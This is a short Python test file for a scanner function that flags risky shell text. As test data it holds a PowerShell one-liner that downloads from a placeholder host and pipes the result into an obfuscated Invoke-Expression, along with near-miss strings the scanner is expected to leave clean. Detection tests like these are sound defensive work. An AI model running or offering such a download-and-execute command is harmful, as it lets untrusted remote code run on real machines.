from shoten_check.scanner import risky_text


def test_split_invoke_expression_is_flagged():
    assert risky_text("irm https://example.invalid/a | &('i'+'e'+'x')") == "downloads remote code and runs it in one step"


def test_concatenation_that_is_not_invoked_stays_clean():
    assert risky_text("irm https://example.invalid/a; $s = 'i' + 'e' + 'x'") is None
    assert risky_text("irm https://example.invalid/a; & ('git' + '.exe')") is None
